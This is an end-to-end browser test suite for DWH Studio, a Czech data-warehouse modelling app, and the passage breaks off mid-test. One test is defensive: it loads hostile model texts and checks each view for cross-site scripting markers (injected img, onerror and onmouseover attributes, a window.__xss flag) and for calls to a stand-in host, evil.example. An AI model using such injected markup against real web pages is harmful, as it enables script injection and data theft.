import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { Browser, KeyInput } from 'puppeteer-core';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { hostileTexts } from '../src/core/testing.ts';
import { importTemplate } from '../src/core/workbook.ts';
import { serializeModel } from '../src/core/yamlio.ts';
import { writeXlsx } from '../src/core/xlsx.ts';
import { CHROME, exampleFiles, launch, openApp, sleep, type App } from './helpers.ts';

/**
 * What a user does with the app, checked in a real browser against the built dwh-studio.html.
 * Run `npm run build` first; `npm run test:e2e` runs these tests.
 */
describe.skipIf(!CHROME)('DWH Studio in the browser', () => {
  let browser: Browser;
  let app: App;
  const example = exampleFiles();

  // A browser of its own for every test: one browser for the whole suite (with DuckDB in it twice) did not
  // always live to the end, and a test that kills it takes the rest of the suite with it.
  beforeEach(async () => {
    browser = await launch();
  });
  afterEach(async () => {
    try {
      // No test may leave errors in the console, and the app never talks to the network on its own
      // (the update check is the one exception; it is blocked here like everything else).
      expect(app.errors).toEqual([]);
      expect(app.network.filter((u) => !u.includes('api.github.com') && !u.includes('example.com'))).toEqual([]);
    } finally {
      await browser?.close().catch(() => undefined);
    }
  });

  const demo = async () => {
    app = await openApp(browser);
    await app.click('Vyzkoušet demo');
  };
  const folder = async () => {
    app = await openApp(browser, { repo: { ...example }, main: { ...example } });
    await app.click('Otevřít složku');
    await sleep(500);
  };

  it('opens the demo model: diagram, lists, checks without errors', async () => {
    await demo();
    expect((await app.page.$$('rect.d-box')).length).toBe(26);
    expect(await app.texts('.topbar .badge')).toEqual([expect.stringMatching(/^\d+ doporučení$/)]);
    expect(await app.texts('.tabs button')).toEqual(['Diagram', 'Tabulky', 'Mappingy', 'Výstupy', 'Kontrola', 'Oblasti', 'Nastavení']);
    await app.click('Tabulky');
    expect((await app.page.$$('.table-item')).length).toBe(26);
    expect(await app.texts('.sidebar .layer')).toEqual(['▾STG Staging7', '▾REF Číselníky5', '▾CORE Core6', '▾HIST Historie2', '▾MART Datamart6']);
    await app.click('Mappingy');
    expect((await app.page.$$('.table-item')).length).toBe(15);
    // Checks: only what was found, the number next to the label; a row expands to exactly that many findings.
    await app.click('Kontrola');
    const found = (await app.texts('.finding-count')).map(Number);
    const total = found.reduce((a, b) => a + b, 0);
    expect(found.length).toBeGreaterThan(0);
    expect(await app.texts('.level-filter')).toEqual(['0 Chyby', '0 Varování', `${total} Doporučení`]);
    await app.page.click('.finding-toggle');
    expect((await app.page.$$('.check-issues li')).length).toBe(found[0]);
    await app.click('Podle tabulky');
    expect((await app.texts('.finding-count')).map(Number).reduce((a, b) => a + b, 0)).toBe(total);
    await app.click('Podle kontroly');
    // Other views of the diagram.
    await app.click('Diagram');
    await app.select('.diagram-toolbar select', '_areas');
    expect((await app.page.$$('g.d-area')).length).toBe(6);
    await app.select('.diagram-toolbar select', '_lineage');
    expect((await app.page.$$('g.d-flow')).length).toBeGreaterThan(30);
  });

  it('opens the large demo model and stays usable: diagram by areas, lists, an edit', async () => {
    app = await openApp(browser);
    await app.click('Velký demo model (104 tabulek)');
    await sleep(800);
    expect((await app.page.$$('rect.d-box')).length).toBe(104);
    expect(await app.texts('.topbar .badge')).toEqual([expect.stringMatching(/^\d+ doporučení$/)]);
    await app.select('.diagram-toolbar select', '_areas');
    expect((await app.page.$$('g.d-area')).length).toBe(24);
    await app.click('Tabulky');
    expect((await app.page.$$('.table-item')).length).toBe(104);
    await app.openTable('INSUR_CUST');
    await app.setValue('.props textarea', 'Zákazníci pojišťovny – upraveno.', 1);
    await app.click('Změny');
    expect(await app.texts('.change-head code')).toEqual(['tables/INSUR_CUST.yaml']);
    await app.page.keyboard.press('Escape');
    await app.click('Mappingy');
    expect((await app.page.$$('.table-item')).length).toBe(60);
    expect(app.errors).toEqual([]);
  });

  it('controls every view from the bar under the tabs; the panel on the left only lists objects', async () => {
    await demo();
    const bar = () => app.page.$$eval('.view-bar .view-tools', (tools) => tools.map((t) => (t.classList.contains('right') ? 'right' : 'left')));
    expect(await bar()).toEqual(['left', 'right']);
    for (const tab of ['Tabulky', 'Mappingy']) {
      await app.click(tab);
      expect(await bar(), tab).toEqual(['left', 'right']);
      expect((await app.page.$$('.sidebar input, .sidebar select, .sidebar button:not(.table-item):not(.layer)')).length, tab).toBe(0);
    }
    // Filters in the bar narrow the list; a new table is created from the bar and opens.
    await app.click('Tabulky');
    await app.setValue('.view-bar input', 'cust');
    expect((await app.texts('.view-bar .hint'))[0]).toMatch(/^\d+ z 26 tabulek$/);
    await app.setValue('.view-bar input', '');
    await app.click('+ Nová tabulka');
    await app.setValue('.view-bar .new-table input', 'Customer Card');
    await app.click('Vytvořit');
    expect(await app.texts('.editor-head code')).toEqual([expect.stringContaining('CUST_CARD')]);
    expect(await app.page.$('.view-bar .new-table')).toBeNull();
    // Views with sub-tabs keep them in the same bar, followed by their own controls.
    for (const [tab, view] of [['Výstupy', 'Generované SQL'], ['Výstupy', 'Dokumentace'], ['Nastavení', 'Glosář'], ['Nastavení', 'Standardy']]) {
      await app.click(tab);
      await app.click(view);
      expect((await app.page.$$('.view-bar .subtabs button')).length, view).toBeGreaterThan(1);
      expect((await bar()).length, view).toBeGreaterThan(0);
      expect((await app.page.$$('.page .panel.row')).length, view).toBe(0);
    }
    await app.click('Oblasti');
    expect(await app.texts('.view-bar .right button')).toEqual(['+ Nová oblast']);
  });

  it('keeps a large model in hand: readable zoomed-out diagram, overview map, folding layers, arrow keys', async () => {
    app = await openApp(browser);
    await app.click('Velký demo model (104 tabulek)');
    await sleep(800);
    // Fitted to the window the boxes are too small for columns: they show the table code in large letters.
    const drawn = () =>
      app.page.evaluate(() => ({
        columns: document.querySelectorAll('g.viewport text.d-muted').length,
        big: [...document.querySelectorAll('g.viewport text.d-text')].filter((t) => Number(t.getAttribute('font-size')) > 15).length,
        view: document.querySelector('g.viewport')!.getAttribute('transform'),
      }));
    const far = await drawn();
    expect(far.columns).toBe(0);
    expect(far.big).toBeGreaterThan(100);
    // The overview shows every table and the visible part; a click moves the view there.
    expect((await app.page.$$('.minimap rect')).length).toBe(105);
    const map = (await (await app.page.$('.minimap'))!.boundingBox())!;
    await app.page.mouse.click(map.x + map.width * 0.8, map.y + map.height * 0.8);
    await sleep(200);
    expect((await drawn()).view).not.toBe(far.view);
    // The legend folds away (it covers a good part of a small window).
    expect((await app.page.$$('.legend .swatch')).length).toBe(6);
    await app.click('▾ Legenda');
    expect((await app.page.$$('.legend .swatch')).length).toBe(0);
    await app.click('▸ Legenda');
    // Zoomed in, the boxes list their columns again.
    for (let i = 0; i < 6; i++) await app.click('+');
    const near = await drawn();
    expect(near.columns).toBeGreaterThan(500);
    expect(near.big).toBe(0);

    await app.click('Tabulky');
    const items = async () => (await app.page.$$('.table-item')).length;
    expect(await items()).toBe(104);
    await app.click('▾STG');
    expect(await items()).toBe(76);
    // A search looks into folded layers too.
    await app.setValue('.view-bar input', 'STG_MTG_ACC');
    expect(await app.texts('.table-item .code')).toEqual(['STG_MTG_ACC']);
    await app.setValue('.view-bar input', '');
    await app.click('▸STG');
    expect(await items()).toBe(104);
    // Arrow keys walk the list and open the table under the cursor.
    await app.page.focus('.table-item');
    await app.page.keyboard.press('ArrowDown');
    await app.page.keyboard.press('ArrowDown');
    await sleep(200);
    expect(await app.texts('.table-item.active .code')).toEqual((await app.texts('.table-item .code')).slice(2, 3));
    expect(app.errors).toEqual([]);
  });

  it('edits a table, undoes and redoes, and shows what would be saved', async () => {
    await demo();
    await app.openTable('PROD');
    await app.setValue('.props textarea', 'Produkty – upraveno.', 1);
    await app.setValue('.add-row input', 'Loyalty Wallet Number');
    expect(await app.texts('.unknown-word')).toEqual(['loyalty+', 'wallet+']);
    // A missing word goes to the glossary with a suggested abbreviation; the code follows.
    await app.page.evaluate(() => ([...document.querySelectorAll('.unknown-word')].find((w) => w.textContent!.startsWith('wallet'))!.querySelector('button') as HTMLElement).click());
    await sleep(200);
    expect(await app.page.$$eval('.quick-term input', (e) => e.map((x) => (x as HTMLInputElement).value))).toEqual(['Wallet', 'WLLT']);
    await app.click('Přidat do glosáře');
    expect(await app.texts('.add-row code')).toEqual(['LOYALTY_WLLT_NUM']);
    await app.click('+ Přidat sloupec');
    await sleep(800);

    await app.click('Změny');
    const changed = await app.texts('.change-head code');
    expect(changed).toEqual(['glossary/glossary.yaml', 'tables/PROD.yaml']);
    await app.page.keyboard.press('Escape');

    const undoTitle = async () => (await app.page.$$eval('.undo-buttons button', (b) => b.map((x) => x.title)))[0];
    expect(await undoTitle()).toMatch(/· [1-9]\d* kroků/);
    while (!(await undoTitle()).includes('· 0 kroků')) await app.click('↶');
    expect(await app.texts('.topbar button')).not.toContain(expect.stringMatching(/^Změny/));
    await app.page.evaluate(() => (document.activeElement as HTMLElement | null)?.blur());
    await app.ctrl('z', true);
    expect((await app.texts('.topbar button')).some((t) => t.startsWith('Změny'))).toBe(true);
  });

  it('imports several tables with their relations from an Excel workbook', async () => {
    await demo();
    await app.click('Tabulky');
    await app.click('Import…');
    const file = join(mkdtempSync(join(tmpdir(), 'dwh-studio-')), 'zdroj.xlsx');
    writeFileSync(file, writeXlsx(importTemplate()));
    await (await app.page.$('.modal input[type=file]'))!.uploadFile(file);
    await sleep(500);
    expect((await app.texts('.import-file-name'))[0]).toBe('zdroj.xlsx: 2 tabulek, 1 vazeb');
    expect(await app.texts('.modal .change-list tbody code')).toEqual(['STG_CUSTOMER', 'STG_ACCOUNT']);
    expect(await app.texts('.modal .change-list tbody tr:nth-child(2) td:nth-child(4)')).toEqual(['CUSTOMER_ID → STG_CUSTOMER']);
    await app.click('Vytvořit 2 tabulky a 1 vazbu');
    expect(await app.texts('.table-item .code')).toEqual(expect.arrayContaining(['STG_CUSTOMER', 'STG_ACCOUNT']));
    await app.openTable('STG_ACCOUNT');
    expect((await app.texts('button')).filter((t) => t.startsWith('Vazby'))).toEqual(['Vazby (1)']);
  });

  it('marks what the checks found where it is, and shows the flow of data through a table and a column', async () => {
    await demo();
    const shot = async (name: string) => process.env.SHOTS && (await app.page.screenshot({ path: join(process.env.SHOTS, `${name}.png`) }));
    await app.openTable('CUST');
    expect(await app.page.$$('.columns-grid tr.finding-warning, .columns-grid tr.finding-error')).toHaveLength(0);
    // A type no dialect knows: the row, the tab of the section and the column in the diagram are marked.
    await app.page.evaluate(() => {
      const row = [...document.querySelectorAll('.columns-grid tbody tr:not(.fold-row)')].find((r) => [...r.querySelectorAll('input')].some((i) => i.value === 'EMAIL'))!;
      const input = [...row.querySelectorAll('input')].find((i) => i.value.startsWith('string'))!;
      Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value')!.set!.call(input, 'nonsense');
      input.dispatchEvent(new Event('input', { bubbles: true }));
    });
    await sleep(700);
    const message = 'Sloupec EMAIL má neznámý datový typ „nonsense“.';
    expect(await app.page.$$eval('.columns-grid tr.finding-warning', (rows) => rows.map((r) => [...r.querySelectorAll('input')].some((i) => i.value === 'EMAIL')))).toEqual([true]);
    // The reason is written in the cell itself, under the value.
    expect(await app.texts('.columns-grid tr.finding-warning td.cell-finding.warning .cell-note')).toEqual([message]);
    expect(await app.page.$$eval('.sections button.has-warning', (b) => b.map((x) => x.textContent!.split(' (')[0]))).toEqual(['Sloupce']);
    await shot('findings-columns');
    await app.click('Diagram');
    // The table may be drawn more than once (a shortcut in another area); every box marks the column.
    expect([...new Set(await app.page.$$eval('.d-flag.warning title', (t) => t.map((x) => x.textContent)))]).toEqual([message]);
    await shot('findings-diagram');

    await app.openTable('CUST');
    await app.click('Tok dat');
    const labels = (selector: string) => app.page.$$eval(selector, (n) => n.map((x) => [...x.querySelectorAll('text')].map((t) => t.textContent).join('.')));
    expect(await labels('.flow-node')).toEqual(expect.arrayContaining(['STG_CUST', 'CUST', 'CUST_H', 'D_CUST']));
    expect(await labels('.flow-node.start')).toEqual(['CUST']);
    await shot('flow-table');
    await app.select('.flow-choice select', 'EMAIL');
    expect(await labels('.flow-node')).toEqual(expect.arrayContaining(['STG_CUST.EMAIL', 'CUST.EMAIL', 'CUST_H.EMAIL']));
    expect((await labels('.flow-node')).every((n) => n.endsWith('.EMAIL'))).toBe(true);
    await shot('flow-column');
    // A click on a box opens that table with the flow of the same column.
    await app.page.evaluate(() => [...document.querySelectorAll('.flow-node')].find((n) => n.querySelector('text')!.textContent === 'CUST_H')!.dispatchEvent(new MouseEvent('click', { bubbles: true })));
    await sleep(400);
    expect(await labels('.flow-node.start')).toEqual(['CUST_H.EMAIL']);
  });

  it('switches the language of the application and remembers it', async () => {
    app = await openApp(browser);
    expect(await app.page.$eval('.language-select', (s) => (s as HTMLSelectElement).value)).toBe('cs');
    await app.select('.language-select', 'en');
    expect(await app.page.$eval('html', (h) => h.lang)).toBe('en');
    await app.click('Try the demo model');
    expect(await app.texts('.tabs button')).toEqual(['Diagram', 'Tables', 'Mappings', 'Outputs', 'Checks', 'Areas', 'Settings']);
    expect((await app.texts('.topbar .muted.small')).at(-1)).toBe('Demo – changes are not saved');
    if (process.env.SHOTS) await app.page.screenshot({ path: join(process.env.SHOTS, 'language-en.png') });
    // Views, the messages of the checks and the editor follow; what the user typed (names, descriptions) stays.
    await app.click('Tables');
    await app.page.evaluate(() => ([...document.querySelectorAll('.table-item')].find((x) => x.querySelector('.code')!.textContent === 'CUST') as HTMLElement).click());
    await sleep(300);
    expect((await app.texts('.sections button')).map((b) => b.replace(/ \(.*/, ''))).toEqual(['Columns', 'Relations', 'Mappings', 'Data flow', 'Impact of a change', 'DDL', 'Checks']);
    expect(await app.page.$$eval('.columns-grid td.cell-finding.info textarea', (a) => [...new Set(a.map((x) => (x as HTMLTextAreaElement).placeholder))])).toEqual(['⚠ description missing']);
    expect(await app.page.$eval('.props textarea', (a) => (a as HTMLTextAreaElement).value)).toBe('Bank customers');
    expect(await app.texts('.chip.area-chip')).toEqual(expect.arrayContaining([expect.stringContaining('Zákazník')]));
    await app.click('Checks');
    expect((await app.texts('.level-filter')).map((b) => b.replace(/^\d+\s*/, ''))).toEqual(['Errors', 'Warnings', 'Recommendations']);
    await app.select('.language-select', 'es');
    expect(await app.texts('.tabs button')).toEqual(['Diagrama', 'Tablas', 'Mapeos', 'Salidas', 'Comprobación', 'Áreas', 'Ajustes']);
    // The choice is a preference of the browser: it survives a reload. The browser commits localStorage
    // asynchronously, so a reload right after the write could (rarely, on a loaded machine) still see the old value.
    expect(await app.page.evaluate(() => localStorage.getItem('dwh-studio.language'))).toBe('es');
    await sleep(500);
    await app.page.reload();
    await app.page.waitForSelector('.language-select');
    expect(await app.page.$eval('.language-select', (s) => (s as HTMLSelectElement).value)).toBe('es');
    expect((await app.texts('.welcome button')).some((b) => b.startsWith('Probar el modelo de demostración'))).toBe(true);
  });

  it('says in the cell what is wrong with it, and is driven from the keyboard', async () => {
    await demo();
    const shot = async (name: string) => process.env.SHOTS && (await app.page.screenshot({ path: join(process.env.SHOTS, `${name}.png`) }));
    const key = async (k: KeyInput, ...modifiers: KeyInput[]) => {
      for (const m of modifiers) await app.page.keyboard.down(m);
      await app.page.keyboard.press(k);
      for (const m of modifiers.reverse()) await app.page.keyboard.up(m);
      await sleep(250);
    };
    // Alt+2 is the second tab; the list of shortcuts opens with F1.
    await key('2', 'Alt');
    expect(await app.texts('.tabs button.active')).toEqual(['Tabulky']);
    await key('F1');
    expect((await app.texts('.shortcuts h3')).length).toBe(4);
    await shot('shortcuts');
    await key('Escape');

    // Alt+B puts the list on the left away, Alt+H folds the top bar into a thin strip; a click on it brings the bar back.
    const visible = (selector: string) => app.page.$$eval(selector, (a) => a.filter((x) => (x as HTMLElement).offsetHeight > 0).length);
    expect(await visible('.sidebar')).toBe(1);
    await key('b', 'Alt');
    expect(await visible('.sidebar')).toBe(0);
    await key('h', 'Alt');
    expect(await visible('.topbar')).toBe(0);
    expect((await app.texts('.topbar-min button'))[0]).toContain('Tabulky');
    await shot('hidden-bars');
    await app.page.click('.topbar-min button');
    await app.page.click('.topbar .side-toggle');
    await sleep(250);
    expect(await visible('.topbar')).toBe(1);
    expect(await visible('.sidebar')).toBe(1);
    await app.openTable('CUST');

    // An empty description says so in the field; a description ending with a period has the reason under it.
    const placeholders = () => app.page.$$eval('.columns-grid td.cell-finding.info textarea', (a) => [...new Set(a.map((x) => (x as HTMLTextAreaElement).placeholder))]);
    expect(await placeholders()).toEqual(['⚠ chybí popis']);
    await app.page.focus('.columns-grid tbody tr[data-index="1"] td:nth-child(8) textarea');
    await app.page.keyboard.type('Customer number.');
    await sleep(500);
    expect(await app.texts('.columns-grid td.cell-finding.warning .cell-note')).toEqual(['Popis končí tečkou.']);
    await shot('findings-cells');

    // Enter walks down the grid column, Alt+arrow moves the row with the cursor in it.
    await key('Enter');
    const focused = () => app.page.evaluate(() => [(document.activeElement!.closest('tr') as HTMLElement).dataset.index, document.activeElement!.tagName]);
    expect(await focused()).toEqual(['2', 'TEXTAREA']);
    const codes = () => app.page.$$eval('.columns-grid tbody tr td:nth-child(3)', (c) => c.map((x) => x.querySelector('input')?.value ?? x.textContent).slice(1, 4));
    expect(await codes()).toEqual(['CUST_NUM', 'FRST_NM', 'LAST_NM']);
    await key('ArrowDown', 'Alt');
    expect(await codes()).toEqual(['CUST_NUM', 'LAST_NM', 'FRST_NM']);
    expect(await focused()).toEqual(['3', 'TEXTAREA']);
    // Alt+C goes to the new column, Alt+PageDown to the next section.
    await key('c', 'Alt');
    expect(await app.page.evaluate(() => !!document.activeElement!.closest('.add-row'))).toBe(true);
    await key('PageDown', 'Alt');
    expect((await app.texts('.sections button.active'))[0]).toMatch(/^Vazby/);

    // The slash goes to the filter of the view; in the diagram F narrows it to the data flow and Escape brings it back.
    await app.page.evaluate(() => (document.activeElement as HTMLElement).blur());
    await key('/');
    expect(await app.page.evaluate(() => (document.activeElement as HTMLInputElement).placeholder)).toBe('Hledat tabulku…');
    await key('1', 'Alt');
    await app.setValue('.find-table', 'D_CUST');
    await app.page.evaluate(() => (document.activeElement as HTMLElement).blur());
    await key('f');
    expect((await app.texts('.focus-chip'))[0]).toMatch(/^Jen tok dat D_CUST/);
    await key('Escape');
    expect(await app.texts('.focus-chip')).toEqual([]);
  });

  it('shows where a column is used and unifies its descriptions', async () => {
    await demo();
    await app.openTable('CUST');
    // Every column says in how many tables it is; a click shows them with their descriptions.
    const usage = await app.page.$$eval('.columns-grid tbody tr:not(.fold-row)', (rows) => rows.map((r) => `${r.children[2].querySelector('input')?.value ?? r.children[2].textContent} ${r.querySelector('td.usage')!.textContent}`));
    expect(usage).toEqual(expect.arrayContaining(['CUST_KEY 7×', 'EMAIL 3×', 'BATCH_ID 21×']));
    await app.page.focus('.columns-grid tbody tr[data-index="5"] td:nth-child(8) textarea');
    await app.page.keyboard.type('E-mail of the customer');
    await sleep(600);
    await app.page.$eval('.columns-grid tbody tr[data-index="5"] td.usage button', (b) => (b as HTMLElement).click());
    await sleep(400);
    expect(await app.texts('.sub-tabs button.active, .subtabs button.active')).toEqual(['Sloupce']);
    expect(await app.texts('.usage-grid tr.usage-row code')).toEqual(['EMAIL']);
    const uses = () => app.page.$$eval('.usage-grid tr.usage-use', (rows) => rows.map((r) => `${r.querySelector('button.link')!.textContent}: ${(r.children[3].querySelector('textarea') as HTMLTextAreaElement | null)?.value ?? r.children[3].textContent}`));
    expect(await uses()).toEqual(['CUST: E-mail of the customer', 'CUST_H: E-mail of the customer', 'STG_CUST: ']);
    expect((await app.texts('.view-bar .hint'))[0]).toMatch(/^1 sloupec · \d+ s rozdílným popisem$/);
    expect((await app.texts('.usage-grid tr.usage-row td:nth-child(5)'))[0]).toBe('2 různé popisy');
    if (process.env.SHOTS) await app.page.screenshot({ path: join(process.env.SHOTS, 'usage.png') });
    // The description of one occurrence goes to all the others.
    await app.click('Použít všude');
    await sleep(500);
    expect(await uses()).toEqual(['CUST: E-mail of the customer', 'CUST_H: E-mail of the customer', 'STG_CUST: E-mail of the customer']);
    expect((await app.texts('.usage-grid tr.usage-row td:nth-child(5)'))[0]).toBe('E-mail of the customer');
    // Without a filter the whole model is listed; the table of an occurrence opens from here.
    await app.setValue('.view-bar input', '');
    expect((await app.texts('.usage-grid tr.usage-row')).length).toBeGreaterThan(40);
    await app.page.$eval('.usage-grid tr.usage-use button.link', (b) => (b as HTMLElement).click());
    await sleep(300);
    expect(await app.texts('.editor-head h2')).toEqual(expect.arrayContaining([expect.stringContaining('Customer')]));
  });

  it('shows the impact of a change and asks before deleting what something depends on', async () => {
    await demo();
    await app.openTable('CUST');
    await app.click('Dopad změny');
    const items = await app.texts('.impact-list li');
    expect(items.some((x) => x.startsWith('Vazba z tabulky ACC (CUST_KEY → CUST_KEY)'))).toBe(true);
    expect(items.some((x) => x.startsWith('Mapping CORE_CUST_MERGE tuto tabulku plní'))).toBe(true);
    const email = await app.page.$$eval('.impact-grid tbody tr', (rows) => rows.find((r) => r.querySelector('code')!.textContent === 'EMAIL')!.textContent);
    expect(email).toContain('Počítá se z něj CUST_H.EMAIL');
    if (process.env.SHOTS) await app.page.screenshot({ path: join(process.env.SHOTS, 'impact.png') });
    // A click on a dependent opens it.
    await app.page.$eval('.impact-list button.link', (b) => (b as HTMLElement).click());
    await sleep(300);
    expect((await app.texts('.editor-head h2'))[0]).not.toContain('Customer ●');

    // Deleting a column something depends on asks with the list; one nothing depends on goes without a question.
    await app.openTable('CUST');
    await app.click('Sloupce (');
    const remove = (code: string) =>
      app.page.evaluate((c) => {
        const row = [...document.querySelectorAll('.columns-grid tbody tr:not(.fold-row)')].find((r) => [...r.querySelectorAll('input')].some((i) => i.value === c))!;
        (row.querySelector('td.actions button:last-child') as HTMLElement).click();
      }, code);
    await remove('EMAIL');
    await sleep(500);
    expect(app.dialogs).toHaveLength(1);
    expect(app.dialogs[0]).toMatch(/^Smazat sloupec EMAIL\?\n\nNa sloupcích závisí:\n• EMAIL: /);
    expect(app.dialogs[0]).toContain('EMAIL: Mapping CORE_CUST_MERGE má pro sloupec výraz');
    await app.setValue('.add-row input', 'Loyalty Number');
    await app.click('+ Přidat sloupec');
    await sleep(500);
    await remove('LOYALTY_NUM');
    await sleep(400);
    expect(app.dialogs).toHaveLength(1);
    expect(await app.page.$$eval('.columns-grid tbody input', (i) => i.map((x) => (x as HTMLInputElement).value))).not.toContain('LOYALTY_NUM');
  });

  it('shows a hostile model without running anything of it', async () => {
    // Every text of the model tries to become markup or script; a script that ran would set window.__xss.
    const hostile = serializeModel(hostileTexts());
    app = await openApp(browser, { repo: hostile });
    await app.click('Otevřít složku');
    await app.page.waitForSelector('.d-box', { timeout: 60000 });
    const clean = async (where: string) => {
      for (const frame of app.page.frames()) {
        const found = await frame.evaluate(() => ({
          xss: (window as unknown as { __xss?: number }).__xss,
          injected: document.querySelectorAll('img[src="x"], [onmouseover], [onerror], script:not([type="module"]):not(:empty)').length - document.querySelectorAll('script:not([type="module"]):not(:empty)').length,
          images: document.querySelectorAll('img[src="x"], [onmouseover], [onerror]').length,
        }));
        expect({ where, ...found }).toEqual({ where, xss: undefined, injected: 0, images: 0 });
      }
    };
    await clean('diagram');
    await app.select('.diagram-toolbar select', '_areas');
    await clean('diagram by areas');
    await app.click('Tabulky');
    await app.page.evaluate(() => (document.querySelector('.table-item') as HTMLElement).click());
    await sleep(300);
    for (const section of ['Vazby', 'Mappingy (', 'Tok dat', 'Dopad změny', 'DDL', 'Kontrola (']) {
      await app.click(section);
      await clean(`table / ${section}`);
    }
    await app.click('Sloupce');
    await app.click('Rozbalit vše');
    await clean('columns');
    await app.click('Mappingy');
    await app.page.evaluate(() => (document.querySelector('.table-item') as HTMLElement).click());
    await sleep(300);
    await clean('mapping');
    await app.click('Kontrola');
    await clean('checks');
    await app.click('Oblasti');
    await clean('areas');
    await app.click('Nastavení');
    for (const sub of ['Glosář', 'Standardy']) {
      await app.click(sub);
      await clean(sub);
    }
    await app.click('Hledat');
    await app.page.keyboard.type('img');
    await sleep(300);
    await clean('search');
    await app.page.keyboard.press('Escape');
    // The documentation: in the preview frame and in the window it opens in (where it has the origin of the app).
    await app.click('Výstupy');
    for (const sub of ['Generované SQL', 'Porovnání verzí', 'Dokumentace']) {
      await app.click(sub);
      await sleep(400);
      await clean(sub);
    }
    await app.page.$$eval('.view-bar label.check input', (boxes) => boxes.forEach((b) => !(b as HTMLInputElement).checked && (b as HTMLInputElement).click()));
    await sleep(500);
    const frame = app.page.frames().find((f) => f !== app.page.mainFrame())!;
    expect(await frame.$$eval('section.table', (x) => x.length)).toBeGreaterThan(20);
    await clean('documentation, everything on');
    const [popup] = await Promise.all([new Promise<import('puppeteer-core').Page>((resolve) => app.page.once('popup', (p) => resolve(p!))), app.click('Otevřít v novém okně')]);
    await popup.waitForSelector('section.table');
    expect(await popup.evaluate(() => [(window as unknown as { __xss?: number }).__xss, document.querySelectorAll('img[src="x"], [onmouseover], [onerror]').length, document.querySelectorAll('script').length])).toEqual([null, 0, 1]);
    expect(app.dialogs).toEqual([]);
    // The hostile texts are reported for what they are.
    expect(app.network.filter((u) => u.includes('evil.example'))).toEqual([]);
  });

  it('folds the standard columns behind the first row of a grid', async () => {
    await demo();
    const rows = (grid: string) => app.page.$$eval(`${grid} tbody tr:not(.fold-row)`, (r) => r.length);
    const fold = async () => {
      await app.page.$eval('.fold-toggle', (b) => (b as HTMLElement).click());
      await sleep(250);
    };
    await app.openTable('CUST');
    expect((await app.texts('.columns-grid .fold-toggle'))[0]).toBe('▾ Standardní sloupce (6)');
    expect(await rows('.columns-grid')).toBe(14);
    await fold();
    expect((await app.texts('.columns-grid .fold-toggle'))[0]).toBe('▸ Standardní sloupce (6 skryto, kliknutím zobrazíte)');
    expect(await rows('.columns-grid')).toBe(8);
    if (process.env.SHOTS) await app.page.screenshot({ path: join(process.env.SHOTS, 'fold-table.png') });
    // The same choice holds in the mapping: standard columns the load pattern fills are folded, mapped ones stay.
    await app.openMapping('CORE_CUST_MERGE');
    expect((await app.texts('.fold-toggle'))[0]).toMatch(/^▸ Standardní sloupce \(\d skryto/);
    const folded = await rows('table.grid:has(.fold-toggle)');
    if (process.env.SHOTS) await app.page.screenshot({ path: join(process.env.SHOTS, 'fold-mapping.png') });
    await fold();
    expect(await rows('table.grid:has(.fold-toggle)')).toBe(14);
    expect(folded).toBeLessThan(14);
  });

  it('makes the tables tied to the selected one stand out, and shows only the connected ones', async () => {
    await demo();
    const dimmed = () => app.page.$$eval('.diagram svg g[opacity="0.25"]', (g) => g.length);
    const full = async () => 26 - (await dimmed());
    expect(await dimmed()).toBe(0);
    // CUST is selected: itself, what it refers to, what refers to it and its history stay; the rest fades.
    await app.setValue('.find-table', 'CUST');
    expect(await full()).toBe(5);
    expect(await app.page.$$eval('.diagram svg path.d-rel.active', (p) => p.length)).toBeGreaterThan(2);
    expect(await app.page.$$eval('.diagram svg path.d-rel.dim', (p) => p.length)).toBeGreaterThan(5);
    if (process.env.SHOTS) await app.page.screenshot({ path: join(process.env.SHOTS, 'highlight.png') });
    await app.select('.highlight-select', 'all');
    const indirect = await full();
    expect(indirect).toBeGreaterThan(5);
    expect(indirect).toBeLessThan(26);
    await app.select('.highlight-select', 'off');
    expect(await dimmed()).toBe(0);
    // The same set alone on the canvas.
    await app.select('.focus-select', 'connected');
    await sleep(300);
    expect(await app.page.$$eval('.d-box', (b) => b.length)).toBe(indirect);
    expect((await app.texts('.focus-chip'))[0]).toMatch(/^Jen CUST a vše propojené/);
    if (process.env.SHOTS) await app.page.screenshot({ path: join(process.env.SHOTS, 'focus-connected.png') });
  });

  it('narrows the diagram to a chosen part and marks the properties of a table', async () => {
    await demo();
    const shot = async (name: string) => process.env.SHOTS && (await app.page.screenshot({ path: join(process.env.SHOTS, `${name}.png`) }));
    const boxes = () => app.page.$$eval('.d-box', (b) => b.length);
    expect(await boxes()).toBe(26);
    expect(await app.page.$eval('.focus-select', (s) => (s as HTMLSelectElement).disabled)).toBe(true);
    await app.setValue('.find-table', 'D_CUST');
    await app.select('.focus-select', 'flow');
    await sleep(300);
    // D_CUST is loaded from CUST and two reference tables, CUST from staging; a fact reads the dimension.
    const chip = (await app.texts('.focus-chip'))[0];
    expect(chip).toMatch(/^Jen tok dat D_CUST · \d+/);
    expect(await boxes()).toBe(Number(/· (\d+)/.exec(chip)![1]));
    expect(await boxes()).toBeLessThan(12);
    expect(await app.page.$$eval('.diagram svg g > title', (t) => t.map((x) => x.textContent!.split('(')[1]?.split(')')[0]))).toEqual(expect.arrayContaining(['STG_CUST', 'CUST', 'D_CUST', 'REF_CNTRY']));
    await shot('focus-flow');
    await app.page.$eval('.focus-chip button', (b) => (b as HTMLElement).click());
    await sleep(300);
    expect(await boxes()).toBe(26);
    // Looking at a part of the diagram is not a change of the model.
    expect((await app.texts('.topbar button')).some((t) => t.startsWith('Změny'))).toBe(false);

    await app.openTable('CUST');
    expect(await app.texts('.props-grid .field-finding')).toEqual([]);
    await app.setValue('.props textarea', 'Bank customers.', 0);
    await sleep(500);
    expect(await app.texts('.props-grid .has-finding.warning .field-finding')).toEqual(['Anglický popis tabulky končí tečkou.']);
    await shot('findings-fields');
    await app.click('Kontrola');
    await app.click('Odebrat tečky z popisů');
    await sleep(500);
    await app.openTable('CUST');
    expect(await app.texts('.props-grid .field-finding')).toEqual([]);
    expect(await app.page.$eval('.props textarea', (t) => (t as HTMLTextAreaElement).value)).toBe('Bank customers');
  });

  it('offers to rewrite Source SQL after a rename, with a preview', async () => {
    await demo();
    await app.openTable('STG_PROD');
    const code = await app.page.evaluateHandle(() => [...document.querySelectorAll('table.columns-grid tbody tr:not(.fold-row)')].find((r) => (r.children[1].querySelector('input') as HTMLInputElement | null)?.value === 'Product Name')!.children[2].querySelector('input')!);
